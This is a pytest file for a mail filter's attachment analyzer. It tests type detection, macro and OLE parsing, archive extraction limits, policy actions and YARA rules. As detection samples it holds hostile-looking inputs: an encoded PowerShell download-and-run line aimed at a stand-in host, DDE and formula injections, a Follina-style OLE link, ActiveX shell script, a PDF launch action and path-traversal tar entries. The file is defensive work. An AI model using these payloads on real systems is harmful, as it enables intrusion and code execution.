"""Pièces jointes : types réels, archives, macros, analyse statique, YARA et politique (échantillons inoffensifs)."""
import os
import random
import subprocess
import sys
import time
import zipfile

import pytest

from conftest import ROOT

sys.path += [str(ROOT / "appliance" / "files"), str(ROOT / "tools" / "bench")]
import filesamples as s  # noqa: E402
import spambuntu_engines as engines  # noqa: E402
import spambuntu_files as files  # noqa: E402
import spambuntu_filetypes as ft  # noqa: E402
import spambuntu_ole as ole  # noqa: E402
import spambuntu_static as static  # noqa: E402
import spambuntu_unpack as up  # noqa: E402
import spambuntu_yara as yr  # noqa: E402

try:
    import yara  # noqa: F401
    HAS_YARA = True
except ImportError:
    HAS_YARA = False
needs_7z = pytest.mark.skipif(not os.path.exists(up.SEVENZIP), reason="7zip absent")
needs_yara = pytest.mark.skipif(not HAS_YARA, reason="python3-yara absent")


@pytest.fixture
def make(tmp_path, monkeypatch):
    """Moteur avec une configuration modifiée : make(policy={...}, yara={...})."""
    monkeypatch.setattr(up, "WORK_DIR", str(tmp_path / "work"))

    def factory(yara_conf=None, clamav=None, cache=None, **attachments):
        cfg, eng = files.load_config(tmp_path / "absent")
        cfg["policy"].update(attachments.pop("policy", {}))
        cfg.update(attachments)
        eng["yara"].update(yara_conf or {})
        eng["clamav"].update(clamav or {})
        return files.Analyzer(cfg, eng, cache)
    return factory


def names(result):
    return {x["name"] for x in result["symbols"]}


def codes(report):
    return {f["code"] for f in report.findings}


def sevenzip(tmp_path, content, *options, ext="7z"):
    folder = tmp_path / f"a{random.random()}"
    for name, data in content.items():
        (folder / name).parent.mkdir(parents=True, exist_ok=True)
        (folder / name).write_bytes(data)
    subprocess.run([up.SEVENZIP, "a", "-bd", *options, str(folder) + "." + ext, "."], cwd=folder, check=True, capture_output=True)
    return (tmp_path / f"{folder.name}.{ext}").read_bytes()


# ------------------------------------------------------------------ types réels

@pytest.mark.parametrize("name,data,kind,family", [
    ("a.docx", s.docx(), "ooxml-word", "office"), ("a.xls", s.xls97_xlm(), "ole-excel", "office"), ("facture.jpg", s.fake_exe(), "pe", "executable"),
    ("photo.png", s.PNG, "image", "media"), ("a.pdf", s.pdf(), "pdf", "pdf"), ("a.lnk", s.lnk(), "lnk", "shortcut"), ("a.iso", s.iso("A.TXT", b"x"), "iso", "disk_image"),
    ("page.html", b"<!DOCTYPE html><p>x", "html", "html"), ("logo.svg", s.SVG_LOGO, "svg", "html"), ("a.js", b"var a = 1;", "script", "script"), ("a.one", s.onenote(b"x"), "onenote", "onenote"),
    ("notes.txt", "Déjà vu".encode(), "text", "text"), ("x.bin", b"\x07\x01\x99\xfe" * 9, "unknown", "unknown"), ("x.exe", b"\x07\x01\x99\xfe" * 9, "unknown", "executable"),
    ("www.exemple.com", b"une page de texte", "text", "text"), ("rapport.jar", s.zipped({"META-INF/MANIFEST.MF": "x", "A.class": b"\xca\xfe\xba\xbe"}), "jar", "executable"),
    ("m.eml", s.message(), "eml", "message"), ("m.msg", s.msg("a.txt", b"x"), "msg", "message"), ("a.tar.gz", s.tar({"a": b"x"}, "gz"), "gzip", "archive"),
    ("r.txt", b"#!/bin/sh\necho x", "script", "text"), ("a.vbs", "MsgBox 1".encode("utf-16"), "script", "script"), ("", b"", "unknown", "unknown"),
])
def test_type_comes_from_the_content_and_danger_wins(name, data, kind, family):
    assert ft.identify(data, name) == (kind, family)


@pytest.mark.parametrize("name,data,hidden", [
    ("facture.pdf", s.fake_exe(), True), ("photo.jpg", s.PNG, False), ("photo.jpg", s.PHISHING_PAGE, True), ("export.xls", b"<html><table><tr><td>1</td></tr></table></html>", False),
    ("cr.doc", s.docx(), False), ("a.png", s.zipped({"a": "x"}), True), ("lettre.doc", s.rtf(), False), ("inconnu.xyz", s.fake_exe(), False),
])
def test_extensions_that_lie(name, data, hidden):
    assert bool(ft.mismatch(name, *ft.identify(data, name))) is hidden


@pytest.mark.parametrize("name,code", [
    ("facture.pdf.exe", "double_extension"), ("facture.pdf      .exe", "double_extension"), ("photo\u202egpj.exe", "rtlo"), ("a.b.c.pdf", None), ("sauvegarde.tar.gz", None),
    ("setup.1.2.exe", None), ("rapport.pdf .", None), ("facture.pdf                        .scr", "double_extension"),
])
def test_deceptive_names(name, code):
    assert [c for c, _ in ft.name_tricks(name)] == ([code] if code else [])


def test_displayed_names_never_carry_control_characters():
    assert ft.clean_name("a\u202eb\x00\r\nc\u200b") == "a[RTL]b c" or ft.clean_name("a\u202eb\x00\r\nc\u200b") == "a[RTL]bc"
    assert files.option("a[b];{c}\r\nX: y") == "a b c X: y"


# ------------------------------------------------------------------ OLE et VBA

def test_vba_source_is_really_decompressed():
    long_code = "Sub Long_Code()\n" + "\n".join(f"    valeur{i} = {i * 7}   ' ligne {i} répétée répétée" for i in range(900)) + "\nEnd Sub\n"
    for data, prefix in ((s.doc97(long_code), "Macros/VBA"), (s.cfb(s.vba_streams({"M": long_code})), "VBA")):
        project, = ole.vba_projects(ole.CompoundFile(data))
        assert project.path == prefix and long_code.replace("\n", "\r\n") in project.code
    data = bytes(random.Random(1).choices(b"abcdef \r\n", k=20000))
    assert ole.decompress(s.vba_compress(data)) == data


def test_stomped_and_split_macros_are_seen():
    assert "vba_stomping" in codes(static.examine(s.docm(stomped=True), "ooxml-word", "a.docm"))
    assert '"powershell -w hidden' in static.simplify_vba('x = "power" & "sh" & "ell -w hidden"')
    assert static.simplify_vba('y = Chr(99) & ChrW(109) & "d" & StrReverse("exe.")') == 'y = "cmd.exe"'


@pytest.mark.parametrize("bad", [b"", ole.MAGIC, ole.MAGIC + bytes(504), ole.MAGIC + b"\xff" * 5000, s.doc97()[:900], s.doc97()[:1600]])
def test_broken_compound_files_never_crash(bad):
    try:
        ole.vba_projects(ole.CompoundFile(bad))
    except ole.OleError:
        pass


def test_loops_in_a_compound_file_end():
    data = bytearray(s.doc97())
    start = 512 * (1 + int.from_bytes(data[76:80], "little"))
    data[start:start + 512] = b"\x01\x00\x00\x00" * 128             # toutes les chaînes de secteurs bouclent
    started = time.monotonic()
    static.examine(bytes(data), "ole-word", "a.doc")
    assert time.monotonic() - started < 2


# ------------------------------------------------------------------ analyse statique

EQUATION = {"": "0002ce02-0000-0000-c000-000000000046"}


@pytest.mark.parametrize("name,data,expected,verdict", [
    ("cr.docx", s.docx(), set(), "clean"),
    ("macro.docm", s.docm(), {"macro", "macro_auto", "macro_exec", "macro_net"}, "malicious"),
    ("forme.xlsm", s.docm(s.HARMLESS_MACRO), {"macro"}, "clean"),
    ("vieux.doc", s.doc97(), {"macro_auto", "macro_exec"}, "malicious"),
    ("b.xlsx", s.xlsx_xlm(), {"xlm", "xlm_auto", "xlm_exec"}, "malicious"),
    ("b.xls", s.xls97_xlm(), {"xlm", "xlm_auto", "xlm_exec"}, "malicious"),
    ("dde.docx", s.docx(extra={"word/header1.xml": '<w:instrText>DDE</w:instrText><w:instrText>AUTO c:\\\\windows\\\\cmd.exe "/k calc"</w:instrText>'}), {"dde"}, "malicious"),
    ("dde.csv", b"nom;valeur\n=cmd|' /C calc'!A0;3\n", {"dde"}, "malicious"),
    ("liste.csv", b"nom;valeur\n-12;+33 1 02 03 04 05\n=A1+B2;3\n", set(), "clean"),
    ("modele.docx", s.docx(extra={"word/_rels/settings.xml.rels": '<Relationship Type="x/attachedTemplate" Target="https://exemple.invalid/a.dotm" TargetMode="External"/>'}), {"remote_template"}, "suspicious"),
    ("local.docx", s.docx(extra={"word/_rels/settings.xml.rels": '<Relationship Type="x/attachedTemplate" Target="file:///C:\\Modeles\\a.dotx" TargetMode="External"/>'}), set(), "clean"),
    ("lien.docx", s.docx(extra={"word/_rels/document.xml.rels": '<Relationship Type="x/hyperlink" Target="https://exemple.invalid/" TargetMode="External"/>'}), set(), "clean"),
    ("follina.docx", s.docx(extra={"word/_rels/document.xml.rels": '<Relationship Type="x/oleObject" Target="mhtml:http://exemple.invalid/a.html!x-usc:http://exemple.invalid/a.html" TargetMode="External"/>'}),
     {"remote_exploit"}, "malicious"),
    ("eq.doc", s.rtf_object("Equation.3", s.cfb({"Equation Native": s.equation_native(b"A" * 60)}, EQUATION), scramble=True), {"equation", "equation_exploit"}, "malicious"),
    ("eq.docx", s.docx(extra={"word/embeddings/oleObject1.bin": s.cfb({"Equation Native": s.equation_native(b"Times New Roman")}, EQUATION)}), {"equation"}, "clean"),
    ("a.pdf", s.pdf(catalog="/OpenAction [3 0 R /Fit]"), set(), "clean"),
    ("js.pdf", s.pdf_javascript(), {"pdf_js", "pdf_js_risk", "pdf_auto"}, "malicious"),
    ("cache.pdf", s.pdf_javascript(hidden=True), {"pdf_js", "pdf_js_risk", "pdf_auto"}, "malicious"),
    ("nom.pdf", s.pdf([("/S /J#61vaScript /J#53 (app.alert\\(1\\))", None)]), {"pdf_js", "pdf_hidden_names"}, "suspicious"),
    ("formulaire.pdf", s.pdf([("/S /JavaScript /JS (var d = util.printd\\('dd/mm/yyyy', new Date\\(\\)\\);)", None)]), {"pdf_js"}, "clean"),
    ("lance.pdf", s.pdf([("/S /Launch /Win << /F (cmd.exe) /P (/c calc) >>", None)]), {"pdf_launch"}, "malicious"),
    ("facturx.pdf", s.pdf([("/Type /Filespec /AFRelationship /Data /F (factur-x.xml) /EF << /F 5 0 R >>", None), ("/Type /EmbeddedFile", b"<?xml version='1.0'?><a/>")]), {"pdf_embedded"}, "clean"),
    ("a.lnk", s.lnk(padding=200), {"lnk", "command", "lnk_padding"}, "malicious"),
    ("doc.lnk", s.lnk("C:\\Documents\\rapport.docx", ""), {"lnk"}, "clean"),
    ("a.url", b"[InternetShortcut]\r\nURL=file://198.51.100.9/partage/facture.exe\r\n", {"url_exec"}, "malicious"),
    ("site.url", b"[InternetShortcut]\r\nURL=https://exemple.fr/\r\n", {"url_shortcut"}, "clean"),
    ("doc.html", s.smuggling(s.zipped({"facture.js": "x"})), {"html_smuggling"}, "malicious"),
    ("connexion.htm", s.PHISHING_PAGE, {"credential_form"}, "malicious"),
    ("export.html", b"<html><body><h1>Rapport</h1><table><tr><td>42</td></tr></table></body></html>", set(), "clean"),
    ("logo.svg", s.SVG_LOGO, set(), "clean"),
    ("message.svg", s.SVG_ACTIVE, {"svg_script", "svg_active"}, "malicious"),
    ("a.js", b"var s=new ActiveXObject('WScript.Shell');var x=new ActiveXObject('MSXML2.XMLHTTP');s.Run('cmd /c calc');", {"command", "execute", "download"}, "malicious"),
    ("a.rdp", b"full address:s:198.51.100.9\r\ndrivestoredirect:s:*\r\n", {"rdp", "rdp_share"}, "malicious"),
])
def test_static_analysis(make, name, data, expected, verdict):
    node = files.analyze_file(data, name, make(yara_conf={"enabled": False}))["files"][0]
    assert expected <= {f["code"] for f in node["findings"]}, node["findings"]
    assert node["verdict"] == verdict, node["findings"]


def test_phishing_pages_are_reported_as_phishing(make):
    result = files.analyze_file(s.PHISHING_PAGE, "a.htm", make(yara_conf={"enabled": False}))
    assert "SPAMBUNTU_FILE_PHISHING" in names(result) and "SPAMBUNTU_FILE_MALICIOUS" not in names(result)


def test_encoded_powershell_is_decoded():
    import base64
    hidden = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://exemple.invalid/a')".encode("utf-16-le")).decode()
    report = static.examine(f"powershell -nop -w hidden -enc {hidden}".encode(), "script", "a.bat")
    assert {"command", "download", "hidden"} <= codes(report) and any(b"exemple.invalid" in t for _, t in report.texts)


# ------------------------------------------------------------------ conteneurs

@pytest.mark.parametrize("name,data", [
    ("a.zip", s.zipped({"dossier/facture.exe": s.fake_exe()})), ("a.zip", s.zipped({"b.zip": s.zipped({"facture.exe": s.fake_exe()})})), ("m.msg", s.msg("facture.exe", s.fake_exe())),
    ("winmail.dat", s.tnef("facture.exe", s.fake_exe())), ("n.one", s.onenote(s.fake_exe(), "facture.exe")), ("d.docx", s.docx_with_object("facture.exe", s.fake_exe())),
    ("r.rtf", s.rtf_object("Package", s.ole_package("facture.exe", s.fake_exe())[4:], scramble=True)), ("p.pdf", s.pdf_embedded("facture.exe", s.fake_exe())),
    ("m.eml", s.message([("facture.exe", s.fake_exe())])), ("h.html", s.smuggling(s.fake_exe(), "facture.exe")),
    pytest.param("d.iso", s.iso("FACTURE.EXE", s.fake_exe()), marks=needs_7z), pytest.param("t.tgz", s.tar({"x/facture.exe": s.fake_exe()}, "gz"), marks=needs_7z),
])
def test_programs_are_found_inside_containers(make, name, data):
    result = files.analyze_file(data, name, make())
    assert [x for x in result["files"] if x["kind"] == "pe" and x["depth"] > 0], result["files"]
    assert result["action"] == "quarantine" and "SPAMBUNTU_FILE_TYPE_EXECUTABLE" in names(result)


@needs_7z
@pytest.mark.parametrize("options,ext", [(("-pBon2026",), "zip"), (("-pBon2026", "-mem=AES256"), "zip"), (("-pBon2026", "-mhe=on"), "7z"), (("-pBon2026",), "7z")])
def test_password_written_in_the_message_opens_the_archive(make, tmp_path, options, ext):
    archive = sevenzip(tmp_path, {"facture.exe": s.fake_exe(), "lisez-moi.txt": b"x"}, *options, ext=ext)
    mail = s.message([(f"facture.{ext}", archive)], body="Bonjour,\nVeuillez trouver la facture. Le mot de passe est : Bon2026.\n")
    result = files.analyze(mail, make())
    assert any(f["code"] == "password_opened" for x in result["files"] for f in x["findings"])
    assert result["action"] == "quarantine" and "Bon2026" not in str(result)                 # le mot de passe n'est jamais rapporté
    closed = files.analyze(s.message([(f"facture.{ext}", archive)], body="Bonjour"), make(policy={"archive_encrypted": "tag"}))
    assert closed["files"][0]["family"] == "archive_encrypted" and "SPAMBUNTU_FILE_TYPE_ENCRYPTED" in names(closed) and "SPAMBUNTU_POLICY_TAG_ATT" in names(closed)
    untouched = files.analyze(mail, make(open_passwords=False))
    assert untouched["files"][0]["family"] == "archive_encrypted"


@pytest.mark.parametrize("text,expected", [
    ("Le mot de passe est : Facture-2026.", "Facture-2026"), ("mdp: abc123xyz", "abc123xyz"), ("Password: Pa$$w0rd!", "Pa$$w0rd!"), ("Archive password is «hunter2»", "hunter2"),
    ("Mot de passe de l'archive : 4821", "4821"), ("PIN = 0042", "0042"), ("Passwort: Geheim7", "Geheim7"), ("Le code d'accès est XK-77-AB", "XK-77-AB"), ("mot de passe\u00a0:\u00a0Z9y8", "Z9y8"),
])
def test_passwords_are_found_in_ordinary_sentences(text, expected):
    assert expected in up.find_passwords(f"Bonjour,\n{text}\nCordialement")


def test_nesting_bombs_and_limits(make):
    archive = s.zipped({"facture.exe": s.fake_exe()})
    for n in range(8):
        archive = s.zipped({f"n{n}.zip": archive})
    deep = files.analyze_file(archive, "a.zip", make(policy={"archive_unreadable": "reject"}, max_depth=3))
    assert deep["action"] == "reject" and deep["count"] == 4
    bomb = files.analyze_file(s.zipped({"z.bin": bytes(300 * 1024 * 1024)}), "a.zip", make())
    assert bomb["files"][0]["family"] == "archive_unreadable" and bomb["ms"] < 3000
    crowd = files.analyze_file(s.zipped({f"{n}.txt": "x" for n in range(60)}), "a.zip", make(max_files=20))
    assert crowd["files"][0]["family"] == "archive_unreadable"
    assert {files.analyze_file(archive, "a.zip", make(max_depth=3))["action"], bomb["action"], crowd["action"]} == {"quarantine"}      # contenu non contrôlé


@pytest.mark.parametrize("outer", ["zip", pytest.param("tar", marks=needs_7z)])
def test_a_file_too_big_inside_an_archive_is_not_silently_cut(make, outer):
    inner = s.zipped({"facture.exe": s.fake_exe() + bytes(2 << 20)}, zipfile.ZIP_STORED)          # compressible : l'archive extérieure reste petite
    pack = lambda name, data: s.zipped({name: data}) if outer == "zip" else s.tar({name: data}, "gz")      # noqa: E731
    name = "a.zip" if outer == "zip" else "a.tar.gz"
    r = files.analyze_file(pack("doc.zip", inner), name, make(max_file_mb=1, max_depth=6))
    assert r["action"] == "quarantine" and "Mo : contenu non analysé" in r["incomplete"]
    assert files.analyze_file(pack("film.mp4", b"\0\0\0\x18ftypmp42" + bytes(2 << 20)), "a.zip", make(max_file_mb=3))["incomplete"] == ""


@needs_7z
def test_hostile_archives_stay_in_their_directory(make, tmp_path):
    import io
    import tarfile
    out = io.BytesIO()
    with tarfile.open(fileobj=out, mode="w") as archive:
        for name, kind, target in (("lien", tarfile.SYMTYPE, "/etc"), ("lien/piege.txt", tarfile.REGTYPE, ""), ("../../evasion.txt", tarfile.REGTYPE, ""), ("/absolu.txt", tarfile.REGTYPE, ""),
                                   ("dur", tarfile.LNKTYPE, "/etc/passwd"), ("tube", tarfile.FIFOTYPE, "")):
            info = tarfile.TarInfo(name)
            info.type, info.linkname, info.size = kind, target, 4 if kind == tarfile.REGTYPE else 0
            archive.addfile(info, io.BytesIO(b"abcd") if info.size else None)
    result = files.analyze_file(out.getvalue(), "a.tar", make())
    found = {x["name"].rsplit("/", 1)[-1]: x["size"] for x in result["files"][1:]}
    assert {n for n, size in found.items() if size} == {"piege.txt", "evasion.txt", "absolu.txt"}       # ni lien suivi, ni /etc/passwd
    assert not os.path.exists("/etc/piege.txt") and not (tmp_path / "evasion.txt").exists()
    assert os.listdir(tmp_path / "work") == []                                              # rien ne reste après l'analyse


@needs_7z
def test_7z_is_confined(tmp_path):
    """Le sous-processus ne peut écrire que dans son répertoire (Landlock), et il est arrêté à l'échéance."""
    work, other = tmp_path / "dedans", tmp_path / "dehors"
    work.mkdir(), other.mkdir()
    run = subprocess.run(["/bin/sh", "-c", f"echo x > {work}/a; echo x > {other}/a; cat {tmp_path}/secret; cat /etc/passwd"], cwd=work, capture_output=True,
                         preexec_fn=up._confine(str(work), 5, 1 << 20))
    assert (work / "a").exists()
    import ctypes
    if ctypes.CDLL(None).syscall(444, None, ctypes.c_size_t(0), 1) >= 1:
        assert not (other / "a").exists() and b"root:" not in run.stdout
    started = time.monotonic()
    (work / "gros.bin").write_bytes(os.urandom(4 << 20))
    code, _ = up.run_7z(["b", "20"], str(work), 1)
    assert code == -1 and time.monotonic() - started < 4


def test_uuencoded_and_nested_messages(make):
    import binascii
    lines = b"".join(binascii.b2a_uu(s.fake_exe()[i:i + 45]) for i in range(0, len(s.fake_exe()), 45))
    raw = b"From: a@b.test\nSubject: x\n\nBonjour\nbegin 644 facture.exe\n" + lines + b"`\nend\n"
    assert files.analyze(raw, make())["action"] == "quarantine"
    from email.message import EmailMessage
    outer = EmailMessage()
    outer["Subject"] = "Tr"
    outer.set_content("voir")
    import email
    outer.add_attachment(email.message_from_bytes(s.message([("facture.exe", s.fake_exe())]), policy=email.policy.default))
    result = files.analyze(outer.as_bytes(), make())
    assert result["action"] == "quarantine" and any(x["family"] == "message" for x in result["files"])


def test_a_body_is_not_an_attachment(make):
    result = files.analyze(s.message(html="<p>Bonjour <form action='https://exemple.fr'><input type=password></form></p>"), make())
    assert result["count"] == 0 and result["symbols"] == []


# ------------------------------------------------------------------ politique

@pytest.mark.parametrize("action,symbol", [("reject", "SPAMBUNTU_POLICY_REJECT_ATT"), ("quarantine", "SPAMBUNTU_POLICY_QUARANTINE_ATT"), ("tag", "SPAMBUNTU_POLICY_TAG_ATT"),
                                           ("strip", "SPAMBUNTU_FILE_STRIP"), ("allow", None)])
def test_each_action_has_its_symbol(make, action, symbol):
    result = files.analyze(s.message([("facture.exe", s.fake_exe())]), make(policy={"executable": action}))
    policy = {n for n in names(result) if "POLICY" in n or "STRIP" in n}
    assert result["action"] == action and policy == ({symbol} if symbol else set())
    import hashlib
    assert result["strip"] == ([hashlib.sha256(s.fake_exe()).hexdigest()] if action == "strip" else [])


def test_strip_targets_the_whole_attachment_and_a_stronger_action_wins(make):
    archive = s.zipped({"facture.exe": s.fake_exe(), "a.js": "x"})
    import hashlib
    analyzer = make(policy={"executable": "strip", "script": "strip"})
    result = files.analyze(s.message([("a.zip", archive), ("b.pdf", s.pdf())]), analyzer)
    assert result["strip"] == [hashlib.sha256(archive).hexdigest()] and result["action"] == "strip"
    both = files.analyze(s.message([("a.zip", archive)]), make(policy={"executable": "strip", "script": "reject"}))
    assert both["action"] == "reject" and both["strip"] == []


def test_defaults_hold_dangerous_files_and_let_ordinary_mail_through(make):
    analyzer = make()
    for name, data in (("cr.docx", s.docx()), ("tableau.xlsx", s.xlsx()), ("a.pdf", s.pdf()), ("photos.zip", s.zipped({"a.png": s.PNG, "b.pdf": s.pdf()})), ("logo.svg", s.SVG_LOGO), ("rdv.ics", b"BEGIN:VCALENDAR")):
        result = files.analyze(s.message([(name, data)]), analyzer)
        assert result["action"] == "allow" and result["verdict"] == "clean" and not {n for n in names(result) if "TYPE" not in n}, name
    for name, data in (("a.exe", s.fake_exe()), ("a.js", b"x"), ("a.lnk", s.lnk()), ("a.iso", s.iso("A.TXT", b"x")), ("a.docm", s.docm(s.HARMLESS_MACRO))):
        assert files.analyze(s.message([(name, data)]), analyzer)["action"] == "quarantine", name


def test_names_sizes_and_counts(make):
    analyzer = make(blocked_extensions=["dwg"], blocked_extensions_action="reject", allowed_extensions=["py"], blocked_names=["scan_*.pdf"], blocked_names_action="tag",
                    max_size_mb=1, max_size_action="strip", max_count=2, max_count_action="tag")
    one = lambda name, data=b"abc": files.analyze(s.message([(name, data)]), analyzer)        # noqa: E731
    assert one("plan.dwg")["action"] == "reject" and one("outil.py")["action"] == "allow" and one("SCAN_12.PDF", s.pdf())["action"] == "tag"
    assert files.analyze(s.message([("a.zip", s.zipped({"plan.dwg": "x"}))]), analyzer)["action"] == "reject"
    assert one("gros.txt", b"x" * 1_200_000)["action"] == "strip"
    assert one("outil.py", s.fake_exe())["action"] == "quarantine"                         # l'extension autorisée ne couvre pas un contenu déguisé
    assert files.analyze(s.message([(f"{n}.txt", b"x") for n in range(3)]), analyzer)["action"] == "tag"


def test_exceptions_lift_the_type_policy_only(make):
    analyzer = make(exceptions=[{"type": "sender", "value": "partenaire.fr", "families": ["executable"]}, {"type": "recipient", "value": "dev@exemple.fr", "families": []}])
    mail = s.message([("outil.exe", s.fake_exe())])
    run = lambda sender="x@y.test", to=("marie@exemple.fr",), ok=True, raw=mail: files.analyze(raw, analyzer, {"sender": sender, "recipients": list(to), "authenticated": ok})["action"]   # noqa: E731
    assert run("paul@outils.partenaire.fr") == "allow" and run("paul@fauxpartenaire.fr") == "quarantine"
    assert run("paul@partenaire.fr", ok=False) == "quarantine"                             # adresse non authentifiée : peut être usurpée
    assert run(to=["dev@exemple.fr"], ok=False) == "allow" and run(to=["dev@exemple.fr", "marie@exemple.fr"]) == "quarantine"
    assert run("paul@partenaire.fr", raw=s.message([("a.js", b"x")])) == "quarantine"        # famille non couverte
    assert run("paul@partenaire.fr", raw=s.message([("facture.pdf.exe", s.fake_exe())])) == "quarantine"
    assert run(to=["dev@exemple.fr"], raw=s.message([("a.docm", s.docm())])) == "quarantine"  # macro malveillante : jamais levée


def test_hash_lists_apply_inside_archives(make):
    import hashlib
    sample = s.docx()
    blocked = files.analyze(s.message([("a.zip", s.zipped({"b.docx": sample}))]), make(blocked_hashes=[{"sha256": hashlib.sha256(sample).hexdigest(), "note": "campagne 12"}]))
    assert "SPAMBUNTU_HASH_BLOCKED" in names(blocked) and blocked["verdict"] == "malicious" and "campagne 12" in blocked["reasons"][0]["text"]
    macro = s.docm()
    digest = hashlib.sha256(macro).hexdigest()
    allowed = files.analyze(s.message([("a.docm", macro)]), make(allowed_hashes=[{"sha256": digest, "note": ""}]))
    assert allowed["action"] == "allow" and names(allowed) == {"SPAMBUNTU_HASH_ALLOWED"}


def test_the_sandbox_is_told_what_the_administrator_accepts(make):
    import hashlib
    digest = lambda data: hashlib.sha256(data).hexdigest()  # noqa: E731
    macro, script, inner = s.docm(), b"var a = 1;", s.zipped({"outil.js": b"var a = 2;"})
    mail = s.message([("a.docm", macro), ("b.js", script), ("c.zip", inner), ("d.txt", b"texte")])
    default = files.analyze(mail, make())
    assert default["allowed"] == [] and default["accepted"] == []                                   # rien d'accepté expressément
    r = files.analyze(mail, make(allowed_hashes=[{"sha256": digest(macro), "note": ""}], policy={**files.ATTACHMENTS["policy"], "script": "allow"}))
    assert r["allowed"] == [digest(macro)] and r["accepted"] == [digest(script), digest(inner)]     # un fichier texte n'a rien d'un type sensible
    assert files.analyze(mail, make(policy={**files.ATTACHMENTS["policy"], "script": "strip"}))["accepted"] == []


def test_an_incomplete_analysis_can_hold_the_message(make):
    mail = s.message([(f"{n}.txt", b"x") for n in range(3)] + [("a.zip", s.zipped({f"{n}.zip": s.zipped({"x": "y"}) for n in range(9)}))])
    for action, expected in (("allow", "allow"), ("quarantine", "quarantine")):
        result = files.analyze(mail, make(max_files=12, incomplete_action=action))
        assert result["incomplete"] and "SPAMBUNTU_FILE_INCOMPLETE" in names(result) and result["action"] == expected


@pytest.mark.parametrize("what", ["pièces", "fichiers", "temps", "yara", "taille"])
def test_a_message_that_prevents_its_own_analysis_is_held_by_default(make, monkeypatch, what):
    """Une pièce piégée placée après ce qui épuise l'analyse ne doit pas être livrée."""
    trap, analyzer = ("doc.zip", s.zipped({"a.txt": b"x"})), make(**{"fichiers": {"max_files": 12}, "taille": {"max_file_mb": 1}}.get(what, {}))
    before = {"pièces": [(f"{n}.txt", b"%d" % n) for n in range(201)], "fichiers": [("a.zip", s.zipped({f"{n}.txt": b"%d" % n for n in range(30)}))],
              "taille": [("gros.zip", s.zipped({"a.txt": b"x"}) + bytes(1 << 20))]}.get(what, [])
    if what == "temps":
        monkeypatch.setattr(files.up.Budget, "left", lambda self: -1.0)
    if what == "yara":                                                                   # les règles n'ont pas fini : le fichier n'a pas été contrôlé
        monkeypatch.setattr(analyzer.yara, "scan", lambda *a: setattr(analyzer.yara, "timeouts", analyzer.yara.timeouts + 1) or [])
    for _ in range(2):                                                                   # le cache ne doit pas faire passer la seconde fois
        r = files.analyze(s.message([*before, trap]), analyzer)
        assert r["incomplete"] and r["action"] == "quarantine" and {"SPAMBUNTU_FILE_INCOMPLETE", "SPAMBUNTU_POLICY_QUARANTINE_ATT"} <= names(r)
        assert "analyse incomplète" in r["reasons"][-1]["text"] and r["late"] is (what in ("temps", "yara"))


def test_what_counts_as_an_incomplete_analysis(make):
    import hashlib
    video, big = b"\0\0\0\x18ftypmp42" + bytes(1 << 20), s.zipped({"a.txt": b"x"}) + bytes(1 << 20)
    assert files.analyze(s.message([("film.mp4", video)]), make(max_file_mb=1))["action"] == "allow"                     # rien à ouvrir dans une vidéo
    assert files.analyze(s.message([("film.zip", video)]), make(max_file_mb=1))["action"] == "quarantine"                # mais son nom doit le dire aussi
    known = [{"sha256": hashlib.sha256(big).hexdigest(), "note": ""}]
    assert files.analyze(s.message([("a.zip", big)]), make(max_file_mb=1, allowed_hashes=known))["incomplete"] == ""     # empreinte autorisée


def test_verdict_effects(make):
    mail = s.message([("a.csv", b"=cmd|' /C calc'!A0\n")])
    assert names(files.analyze(mail, make(static_malicious="observe"))) == {"SPAMBUNTU_FILE_OBSERVED"}
    assert names(files.analyze(mail, make(static_malicious="reject"))) == {"SPAMBUNTU_FILE_MALICIOUS", "SPAMBUNTU_POLICY_REJECT_ATT"}
    assert names(files.analyze(mail, make(static_malicious="tag"))) == {"SPAMBUNTU_FILE_OBSERVED", "SPAMBUNTU_POLICY_TAG_ATT"}


def test_every_symbol_is_declared_everywhere():
    import re
    declared = {n for n, spec in engines.declared().items() if n.startswith(("SPAMBUNTU_FILE", "SPAMBUNTU_YARA", "SPAMBUNTU_HASH", "SPAMBUNTU_CLAMAV")) or n.endswith("_ATT")}
    lua = (ROOT / "appliance/files/rspamd/spambuntu_files.lua").read_text(encoding="utf-8")
    listed = {f"SPAMBUNTU_{n}" for n in re.findall(r'"((?:FILE|YARA|HASH|CLAMAV|POLICY)_[A-Z_]+)"', lua)}
    code = (ROOT / "appliance/files/spambuntu_files.py").read_text(encoding="utf-8")
    used = {n for n in re.findall(r'"(SPAMBUNTU_[A-Z_]+[A-Z])"', code) if not n.startswith("SPAMBUNTU_FILES")} | {f"SPAMBUNTU_FILE_TYPE_{x}" for x in files.FAMILY_SYMBOLS.values()}
    assert listed == declared and used <= declared


# ------------------------------------------------------------------ YARA

def test_catalogue_describes_every_rule():
    rules = yr.catalogue()
    assert len(rules) >= 45 and len({r["name"] for r in rules}) == len(rules)
    assert all(len(r["description"]) > 15 and r["severity"] in yr.SEVERITIES for r in rules)


@needs_yara
def test_provided_rules_compile_and_match(make):
    scanner = yr.Scanner({"enabled": True})
    assert scanner.errors == [] and scanner.count == len(yr.catalogue())
    analyzer = make(static_malicious="observe", static_suspicious="observe")
    for name, data, rule in (("a.docm", s.docm(), "Macro_Telechargeur"), ("a.lnk", s.lnk(), "Raccourci_Interpreteur"), ("a.html", s.smuggling(s.zipped({"a.js": "x"})), "HTML_Cache_Fichier"),
                             ("b.html", s.PHISHING_PAGE, "Hameconnage_Connexion_Microsoft"), ("a.svg", s.SVG_ACTIVE, "SVG_Script_Actif"), ("e.zip", s.zipped({"eicar.com": s.EICAR}), "Essai_EICAR"),
                             ("e.doc", s.rtf_object("Equation.3", s.cfb({"Equation Native": b"x"}, EQUATION)), "RTF_Editeur_Equations"),
                             ("n.one", s.onenote(b"<hta:application>powershell"), "OneNote_Fichier_Dangereux")):
        assert rule in {y["rule"] for x in files.analyze_file(data, name, analyzer)["files"] for y in x["yara"]}, name


@needs_yara
def test_custom_rules_severity_and_disabling(make):
    rule = 'rule Societe { meta: description = "Marqueur interne" gravite = "%s" strings: $a = "projet-zeus" condition: $a and extension == ".txt" }'
    mail = s.message([("a.txt", b"le projet-zeus avance")])
    run = lambda severity, **yara_conf: names(files.analyze(mail, make(yara_conf={"custom": [{"name": "x", "source": rule % severity}], **yara_conf})))      # noqa: E731
    assert run("malveillant") == {"SPAMBUNTU_YARA_MALWARE", "SPAMBUNTU_POLICY_QUARANTINE_ATT"}
    assert run("malveillant", malicious="reject") == {"SPAMBUNTU_YARA_MALWARE", "SPAMBUNTU_POLICY_REJECT_ATT"}
